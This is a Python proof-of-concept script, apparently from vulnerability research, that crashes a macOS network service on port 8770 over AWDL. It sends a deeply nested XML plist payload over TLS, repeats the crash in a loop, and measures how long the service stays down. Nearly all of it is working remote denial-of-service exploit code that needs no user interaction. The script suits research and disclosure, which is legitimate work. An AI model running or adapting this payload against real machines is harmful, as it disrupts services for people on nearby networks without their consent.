#!/usr/bin/env python3
"""
Impact Assessment for V2 (SIGBUS XMLPlistScanner Stack Overflow)
Tests beyond-crash impact: persistent DoS, launchd throttling, service disruption.

Run this on the ATTACKER machine (remote Mac) targeting THIS machine.
Or run locally with --local.
"""
import socket, ssl, subprocess, time, sys, json, os

TARGET_IP = "fe80::7407:dcff:febd:35b4"  # This Mac's AWDL
SCOPE_ID = 11       # awdl0 scope on the REMOTE Mac
PORT = 8770
DEPTH = 200

def build_payload(depth=200):
    parts = ['<?xml version="1.0" encoding="UTF-8"?>', '<plist version="1.0">']
    for j in range(depth):
        parts.append(f'<dict><key>k{j}</key>')
    parts.append('<string>trigger</string>')
    for j in range(depth):
        parts.append('</dict>')
    parts.append('</plist>')
    body = '\n'.join(parts).encode()
    header = (
        f"POST /Discover HTTP/1.1\r\n"
        f"Host: localhost\r\n"
        f"Content-Length: {len(body)}\r\n"
        f"Content-Type: application/octet-stream\r\n"
        f"Connection: close\r\n"
        f"\r\n"
    ).encode()
    return header + body

def send_crash(target_ip, scope_id, payload, timeout=10):
    try:
        raw = socket.socket(socket.AF_INET6, socket.SOCK_STREAM)
        raw.settimeout(timeout)
        raw.setsockopt(socket.SOL_SOCKET, 0x1104, 1)
        raw.connect((target_ip, PORT, 0, scope_id))
        ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        tls = ctx.wrap_socket(raw, server_hostname="localhost")
        tls.sendall(payload)
        tls.settimeout(3)
        try:
            r = tls.recv(4096)
            result = "response" if r else "no_response"
        except:
            result = "no_response"
        try: tls.close()
        except: pass
        try: raw.close()
        except: pass
        return result
    except ConnectionRefusedError:
        return "connection_refused"
    except Exception as e:
        return f"error:{e}"

def check_port(target_ip, scope_id, timeout=5):
    """Check if port 8770 is reachable (TLS handshake)."""
    try:
        raw = socket.socket(socket.AF_INET6, socket.SOCK_STREAM)
        raw.settimeout(timeout)
        raw.setsockopt(socket.SOL_SOCKET, 0x1104, 1)
        raw.connect((target_ip, PORT, 0, scope_id))
        ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        tls = ctx.wrap_socket(raw, server_hostname="localhost")
        ver = tls.version()
        tls.close()
        raw.close()
        return True
    except:
        return False

payload = build_payload(DEPTH)
print(f"{'='*60}")
print(f"V2 IMPACT ASSESSMENT")
print(f"{'='*60}")
print(f"Target: [{TARGET_IP}]:{PORT}")
print(f"Payload: {len(payload)} bytes, depth={DEPTH}")
print(f"Date: {time.strftime('%Y-%m-%d %H:%M:%S')}")
print()

# ─── TEST 1: Repeated Crash + Launchd Throttle ───
print(f"{'─'*60}")
print("TEST 1: Repeated Crashes & Launchd Throttle Behavior")
print(f"{'─'*60}")
ROUNDS = 8
results = []
for i in range(1, ROUNDS + 1):
    t0 = time.time()
    result = send_crash(TARGET_IP, SCOPE_ID, payload)
    elapsed = time.time() - t0
    print(f"  Round {i}/{ROUNDS}: {result} ({elapsed:.1f}s)")
    
    # Wait for respawn, then check if port comes back
    time.sleep(3)
    
    # Probe port recovery over 15 seconds
    port_up = False
    for probe in range(6):
        if check_port(TARGET_IP, SCOPE_ID, timeout=3):
            port_up = True
            recovery_time = 3 + probe * 2.5
            break
        time.sleep(2.5)
    
    if port_up:
        print(f"    Port 8770 recovered after ~{recovery_time:.0f}s")
    else:
        print(f"    PORT 8770 DID NOT RECOVER within 18s!")
    
    results.append({
        "round": i,
        "send_result": result,
        "send_time": elapsed,
        "port_recovered": port_up,
    })

print()
port_failures = sum(1 for r in results if not r["port_recovered"])
print(f"  Rounds: {ROUNDS}")
print(f"  Port recovery failures: {port_failures}/{ROUNDS}")

# ─── TEST 2: Check Service Window After Crash ───
print()
print(f"{'─'*60}")
print("TEST 2: Service Availability Window During Crash")
print(f"{'─'*60}")
print("  Sending crash payload and rapidly probing port...")

# First ensure port is up
if not check_port(TARGET_IP, SCOPE_ID):
    print("  Port not up. Waiting 10s for recovery...")
    time.sleep(10)

result = send_crash(TARGET_IP, SCOPE_ID, payload)
print(f"  Payload sent: {result}")

# Rapidly probe
probes = []
for i in range(20):
    t0 = time.time()
    up = check_port(TARGET_IP, SCOPE_ID, timeout=2)
    elapsed = time.time() - t0
    probes.append((time.time(), up, elapsed))
    status = "UP" if up else "DOWN"
    print(f"    t+{sum(p[2] for p in probes):.1f}s: {status}")
    if not up:
        time.sleep(1)

down_count = sum(1 for _, up, _ in probes if not up)
total_down_time = sum(e for _, up, e in probes if not up) + down_count  # approx
print(f"\n  Probes: {len(probes)}, Down: {down_count}, Up: {len(probes)-down_count}")
print(f"  Estimated downtime window: ~{total_down_time:.0f}s")

# ─── SUMMARY ───
print()
print(f"{'='*60}")
print("IMPACT SUMMARY")
print(f"{'='*60}")
print(f"  1. Crash reliability:  {sum(1 for r in results if r['send_result']=='no_response')}/{ROUNDS} successful crashes")
print(f"  2. Port non-recovery:  {port_failures}/{ROUNDS} times port 8770 stayed down")
print(f"  3. Service downtime:   ~{total_down_time:.0f}s per crash cycle")
print(f"  4. Payload size:       {len(payload)} bytes (~6 KB)")
print(f"  5. User interaction:   NONE required")
print(f"{'='*60}")
